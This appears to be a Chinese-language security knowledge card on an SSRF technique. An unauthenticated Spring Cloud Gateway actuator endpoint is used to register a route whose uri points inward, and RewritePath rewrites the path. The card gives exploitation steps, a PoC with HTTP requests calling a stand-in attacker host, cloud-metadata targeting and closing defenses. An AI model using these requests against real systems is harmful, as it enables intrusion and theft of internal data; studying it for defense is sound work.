---
id: web-java-framework-spring-cloud-gateway-actuator-route-ssrf
title: Spring Cloud Gateway actuator 路由管理未授权：注册任意 uri 路由并用 RewritePath 改写路径，把网关变成 SSRF 代理
type: scenario
domain: web
path: web/java/framework/spring
technique: spring-cloud-gateway-actuator-route-ssrf
aliases:
- Spring Cloud Gateway SSRF
- actuator gateway routes SSRF
- RewritePath 任意路径
- 网关代理 SSRF
- gateway refresh 路由注入
tags:
- java
- spring
- spring-cloud-gateway
- actuator
- ssrf
- misconfiguration
- rewritepath
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-16'
verification:
  verified_by: verifier-V836
  verified_at: '2026-11-16T00:04:12+08:00'
  notes: 已对照原文与 18 张图片核对：actuator gateway 端点开启方式、routes POST+refresh 流程、RewritePath 正则与 uri 均与原文一致；nc 截图证实 /red/blue 被改写为 /blue 转发；未在本地环境复现
---

## 一句话结论

当 Spring Cloud Gateway 的 actuator gateway 端点被未授权暴露时，攻击者可以 `POST /actuator/gateway/routes/{id}` 注册一条 `uri` 指向任意内网地址的路由，配合 `RewritePath`、`StripPrefix` 或 `SetPath` 过滤器改写请求路径，再 `POST /actuator/gateway/refresh` 使其生效；随后访问该路由的路径，网关就会替攻击者向内网目标发起请求，形成完整 SSRF。该利用只依赖路由代理功能，不依赖 SpEL 求值，在 CVE-2022-22947 修复后仍然可用。

## 原理

- Spring Cloud Gateway 的管理端点 `/actuator/gateway/*` 提供路由的增删改查：`POST /actuator/gateway/routes/{id}` 新增路由，`POST /actuator/gateway/refresh` 清空路由缓存并重新加载。开启方式为 `management.endpoint.gateway.enabled=true`（文章标注为默认值）且 `management.endpoints.web.exposure.include` 包含 `gateway`。
- 路由定义 `RouteDefinition` 包含 `id`、`predicates`、`filters`、`uri`、`order`。`uri` 是下游目标地址，完全由提交者指定；`predicates` 中的 `Path` 决定外部访问哪个路径可命中该路由。
- 命中路由后，Gateway Web Handler 会把请求代理到 `uri`。若不配置过滤器，原始请求路径会原样拼接到下游（文章实测 `/new_route1/123` 被转发为目标上的 `/new_route1/123`），只能访问与外部路径相同的路径。
- `RewritePath` 过滤器用正则对路径做替换：`/red/?(?<path>.*)` → `/${path}` 会把外部 `/red/blue` 改写为 `/blue` 再发给下游，于是攻击者可以代理到内网的任意路径，而不再受外部路径限制；`StripPrefix`（去掉前缀）与 `SetPath`（直接设定路径）同理。
- 由于路由创建与刷新本身就是网关的管理功能，攻击者不需要任何代码漏洞，只需要该管理端点可达且没有认证/内网白名单；一旦满足，网关就相当于一个攻击者可控的 HTTP 代理，可访问内网服务、云元数据地址与仅监听内网的管理接口。

## 触发条件

- 目标使用 Spring Cloud Gateway，且 gateway actuator 端点开启：`management.endpoint.gateway.enabled=true`、`management.endpoints.web.exposure.include` 包含 `gateway`。
- `/actuator/gateway/routes`（POST）与 `/actuator/gateway/refresh` 可被攻击者访问，未启用 Spring Security 认证，或内网 IP 白名单可绕过/攻击者处于白名单网段。
- 攻击者能提交合法路由 JSON（`uri`、`predicates` 必填，`order` 建议提供），并能触发 refresh。
- 目标网络可达攻击者想访问的内网地址（SSRF 的常见目标：云元数据、内部注册中心、管理后台、Redis/数据库 HTTP 接口等）。

## 利用步骤

1. 探测 `/actuator/gateway/routes` 是否可未授权访问；可先 GET 确认端点存在与已注册路由。
2. 向 `/actuator/gateway/routes/red` POST 路由定义：`predicates` 用 `Path` 匹配 `/red/**`；`filters` 用 `RewritePath` 把 `/red/?(?<path>.*)` 改写为 `/${path}`；`uri` 填内网目标地址；`order` 填 0。
3. POST `/actuator/gateway/refresh`，让网关重新加载路由。
4. 访问 `http://gateway/red/<内网路径>`，网关向内网目标发起 `GET /<内网路径>`；用外部监听器或回显确认请求到达。
5. 将 `uri` 换成云元数据 `http://169.254.169.254`、内部管理 API 等，按需改写路径读取敏感数据或触发内网操作。

## PoC

新增路由（原文 JSON，`uri` 换成攻击者监听地址即可验证）：

```http
POST /actuator/gateway/routes/red HTTP/1.1
Host: gateway:8000
Content-Type: application/json

{
  "predicates": [
    {"name": "Path", "args": {"_genkey_0": "/red/**"}}
  ],
  "filters": [
    {"name": "RewritePath", "args": {
      "_genkey_0": "/red/?(?<path>.*)",
      "_genkey_1": "/${path}"
    }}
  ],
  "uri": "http://attacker.example:1234",
  "order": 0
}
```

刷新并触发：

```http
POST /actuator/gateway/refresh HTTP/1.1
Host: gateway:8000

GET /red/blue HTTP/1.1
Host: gateway:8000
```

攻击者监听器收到 `GET /blue HTTP/1.1`，说明路径改写与 SSRF 均成功。原文还演示了不带过滤器时 `/new_route1/123` 被原样转发，作为对照。

## 变体与关联

- 变体：`StripPrefix=1` 去掉一层前缀、`SetPath=/xxx` 直接设定路径，效果与 RewritePath 相同；任何能改写下游路径的内置过滤器都可替代。
- 变体：不配置过滤器时仍可 SSRF，只是下游路径与外部路径一致；对固定路径的内网接口（如 `/actuator/env`）也可直接命中。
- 变体：若 gateway actuator 需要认证但存在弱口令/默认口令或认证绕过，同样可落到本场景。
- 关联：[[web-java-expression-spel-spring-cloud-gateway-22947-actuator-route-rce]]（同一对端点的 SpEL 注入 RCE，修复后 RCE 消失但本卡的代理 SSRF 仍可能保留）；[[pentest-lateral-movement-nacos-config-gateway-route-spel-rce]]（通过配置中心改路由的另一入口）；[[web-java-framework-spring-actuator-env-ak-sk-oss-db-takeover]]（actuator 未授权的信息泄露利用）。

## 检测与防御

- 最小化暴露：生产环境关闭 gateway 管理端点（`management.endpoint.gateway.enabled=false`），或仅暴露 `health`/`info`；`management.endpoints.web.exposure.include` 不要包含 `gateway`。
- 认证与网络隔离：对 `/actuator/**` 加 Spring Security 认证与角色控制；管理端口绑定内网/管理网并限制来源 IP，不要与业务端口同暴露。
- 审计路由：定期比对 `/actuator/gateway/routes` 与配置基线，发现指向非预期内网地址或带 RewritePath 等路径改写过滤器的动态路由立即告警。
- 监控：对 `POST /actuator/gateway/routes/*` 与 `POST /actuator/gateway/refresh` 记录并告警；关注网关对云元数据地址、管理网段的出站请求。
- 修复后复盘：即使升级修复了 CVE-2022-22947，只要 actuator gateway 端点未授权可达，本 SSRF 仍然成立。
